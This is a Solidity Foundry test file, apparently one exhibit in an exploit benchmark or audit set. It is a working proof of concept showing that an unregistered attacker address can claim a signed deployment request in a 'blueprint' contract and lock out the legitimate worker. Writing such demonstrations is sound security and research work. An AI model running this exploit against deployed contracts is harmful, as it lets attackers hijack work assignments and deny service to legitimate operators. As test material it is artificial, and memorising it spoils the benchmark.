// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L09_r1 is ExhibitHarness {
    address constant WORKER = address(0xB0B);
    address constant RELAYER = address(0xCAFE);
    address constant ATTACKER = address(0xBAD);
    uint256 constant SIGNER_PK = 0xA11CE;

    function _createSignedDeployment(bytes32 pid, string memory proposal, string memory url)
        private
        returns (bytes32 req)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(SIGNER_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(RELAYER);
        req = blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, url, sig);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        // Legitimate worker registers.
        vm.prank(WORKER);
        blueprint.setWorkerPublicKey(hex"1234");

        // Baseline: a legitimate worker can claim a fresh request.
        bytes32 pidA = keccak256("projectA");
        bytes32 reqA = _createSignedDeployment(pidA, "proposalA", "app.crestal.network");

        vm.startPrank(WORKER);
        bool okBefore = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidA, reqA)
        );
        vm.stopPrank();
        assertTrue(okBefore, "legitimate claim before attack failed");

        // Attack: relayer submits a signed creation, then an unregistered attacker claims it.
        bytes32 pidB = keccak256("projectB");
        bytes32 reqB = _createSignedDeployment(pidB, "proposalB", "app.crestal.network");

        vm.prank(ATTACKER);
        bool accepted = blueprint.submitDeploymentRequest(pidB, reqB);
        assertTrue(accepted, "unregistered attacker claim failed");

        (, address assignedWorker) = blueprint.requestDeploymentStatus(reqB);
        assertEq(assignedWorker, ATTACKER, "attacker was not assigned as worker");

        // Aftermath: the legitimate worker's fresh claim on the same request now reverts.
        vm.startPrank(WORKER);
        bool okAfter = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidB, reqB)
        );
        vm.stopPrank();
        assertFalse(okAfter, "legitimate claim after attack should revert");
    }
}
